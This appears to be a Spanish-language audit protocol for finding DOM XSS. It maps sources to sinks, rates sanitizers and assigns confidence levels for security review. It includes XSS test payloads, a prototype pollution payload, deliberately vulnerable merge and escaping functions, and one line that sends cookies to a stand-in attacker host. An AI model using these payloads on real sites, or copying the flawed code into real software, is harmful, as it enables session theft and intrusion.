# Protocolo — XSS Sink Analysis

## Metodología: triple pasada

### Pasada A — Inventario de sinks
Recorrer todos los archivos y registrar CADA sink encontrado, sin evaluar todavía si es explotable.

### Pasada B — Inventario de sources
Registrar todos los puntos donde datos externos entran al código JS.

### Pasada C — Tracing source→sink
Por cada sink, rastrear hacia atrás: ¿el dato que llega aquí tiene algún source externo?
Si sí → ¿hay sanitización en el camino?

## Patrones de source — cómo detectarlos

### URL / Query String
```js
location.search                                    → todo el query string
new URLSearchParams(location.search).get('param')  → parámetro específico
location.hash                                      → fragment (#)
location.hash.substring(1)                         → fragment sin #
location.pathname                                  → path
location.href                                      → URL completa
```

### PostMessage
```js
window.addEventListener('message', (event) => {
  // event.data es el source
  // ALERTA si no se valida event.origin
  const data = event.data;
  // ¿data o algún campo de data llega a un sink?
});
```

### Storage
```js
localStorage.getItem('key')     → leer de localStorage
sessionStorage.getItem('key')   → leer de sessionStorage
// Los datos en storage pueden haber sido escritos por otro XSS previo
```

### Input de usuario
```js
document.getElementById('input').value
event.target.value
new FormData(form).get('field')
```

### API Response
```js
fetch('/api/endpoint')
  .then(r => r.json())
  .then(data => {
    // data.campo → ¿llega a un sink?
    // El servidor puede devolver datos controlados por el atacante
  });
```

### Otros
```js
document.referrer              → URL que refirió al usuario
document.cookie                → cookies (si se parsean)
history.state                  → estado de navegación
window.name                    → persiste entre navegaciones
opener.location.href           → ventana que abrió esta
```

## Tracing — cómo seguir el dato

El dato puede transformarse en el camino. Seguir:

```js
// Paso 1: source
const rawParam = new URLSearchParams(location.search).get('msg');

// Paso 2: asignación / transformación
const message = rawParam;                    // alias directo → sigue siendo source
const decoded = decodeURIComponent(rawParam); // decodificado → sigue siendo source
const trimmed = rawParam.trim();             // trim → sigue siendo source
const parsed = JSON.parse(rawParam);         // parseado → parsedObject es source

// Paso 3: ¿hay sanitización?
const clean = DOMPurify.sanitize(rawParam);  // ← sanitizado → confianza BAJA
const escaped = he.escape(rawParam);         // ← sanitizado → confianza BAJA
const encoded = encodeURIComponent(rawParam); // ← parcial, solo en contexto URL

// Paso 4: llega al sink
element.innerHTML = message;     // ← sin sanitizar → CRÍTICO
element.textContent = message;   // ← safe sink → NO reportar
element.innerHTML = clean;       // ← sanitizado → reportar como BAJO / INFO
```

## Patrones de sink compuestos

### innerHTML via jQuery
```js
$('#container').html(userControlledData);
// Equivale a element.innerHTML = userControlledData
```

### eval indirecto
```js
setTimeout(userCode, 1000);          // string → eval
setInterval(userCode, 1000);         // string → eval
new Function('return ' + userExpr)() // → eval
```

### Prototype pollution → XSS
```js
// Vulnerable: merge de objeto sin filtrar __proto__
function merge(target, source) {
  for (let key in source) {
    target[key] = source[key];  // sin filtrar __proto__
  }
}

merge(config, JSON.parse(userInput));
// Si userInput = {"__proto__": {"innerHTML": "<img src=x onerror=alert()>"}}
// → Object.prototype.innerHTML queda contaminado
// → cualquier template que use obj.innerHTML sin inicializar ejecuta el payload
```

### Open redirect → XSS via javascript:
```js
const redirect = new URLSearchParams(location.search).get('next');
location.href = redirect;  // si acepta "javascript:alert(1)" → XSS
window.open(redirect);     // igual
```

### Template strings con HTML
```js
const html = `<div class="user">${userData.bio}</div>`;
container.innerHTML = html;
// userData.bio viene de API → si el servidor devuelve HTML → XSS stored
```

## Evaluación de sanitizadores custom

Si hay una función `escapeHtml`, `sanitize`, `encode` propia — analizar su implementación:

```js
// INSUFICIENTE — solo escapa algunas entidades, bypass posible
function escapeHtml(str) {
  return str.replace(/&/g, '&amp;').replace(/</g, '&lt;');
  // No escapa >, ", ', ` → bypass en atributos HTML
}

// SUFICIENTE para contexto HTML pero no para atributos sin comillas
function escapeHtml(str) {
  return str.replace(/[&<>"'`]/g, char => ({
    '&': '&amp;', '<': '&lt;', '>': '&gt;',
    '"': '&quot;', "'": '&#x27;', '`': '&#x60;'
  }[char]));
}
```

## Niveles de confianza — cuándo asignar cada uno

**ALTA:**
- Traza completa source → sink documentada línea por línea
- Sin sanitizador en el camino
- El source es directamente controlable por el atacante

**MEDIA:**
- Source y sink identificados pero hay transformaciones intermedias no analizadas completamente
- O hay un sanitizador pero su implementación es custom y no se analizó en profundidad
- O la cadena pasa por múltiples funciones sin seguir completamente

**BAJA:**
- Sink detectado pero no se pudo trazar el source con certeza
- O el source requiere condiciones especiales difíciles de cumplir
- O hay un sanitizador conocido pero con bypass conocido aplicable al contexto

## Payloads de prueba por tipo de sink

```
innerHTML / outerHTML:
  <img src=x onerror=alert(document.domain)>
  <svg onload=alert(1)>
  <details open ontoggle=alert(1)>

eval / setTimeout / setInterval / new Function:
  alert(document.cookie)
  fetch('https://attacker.com/'+document.cookie)

href / src atributos:
  javascript:alert(1)
  data:text/html,<script>alert(1)</script>

postMessage:
  targetWindow.postMessage({message: '<img src=x onerror=alert(origin)>'}, '*')

location.href con javascript::
  location.href = "javascript:alert(document.domain)"

Prototype pollution:
  {"__proto__": {"innerHTML": "<img src=x onerror=alert(1)>"}}
  {"constructor": {"prototype": {"innerHTML": "<img src=x onerror=alert(1)>"}}}
```

## Qué NO reportar como XSS

- `element.textContent = data` → safe sink, no ejecuta HTML
- `element.innerText = data` → safe sink
- `element.setAttribute('data-value', data)` → safe, data attributes no ejecutan
- `element.className = data` → safe en la mayoría de contextos
- Sinks con DOMPurify.sanitize() bien aplicado → reportar como INFO si acaso
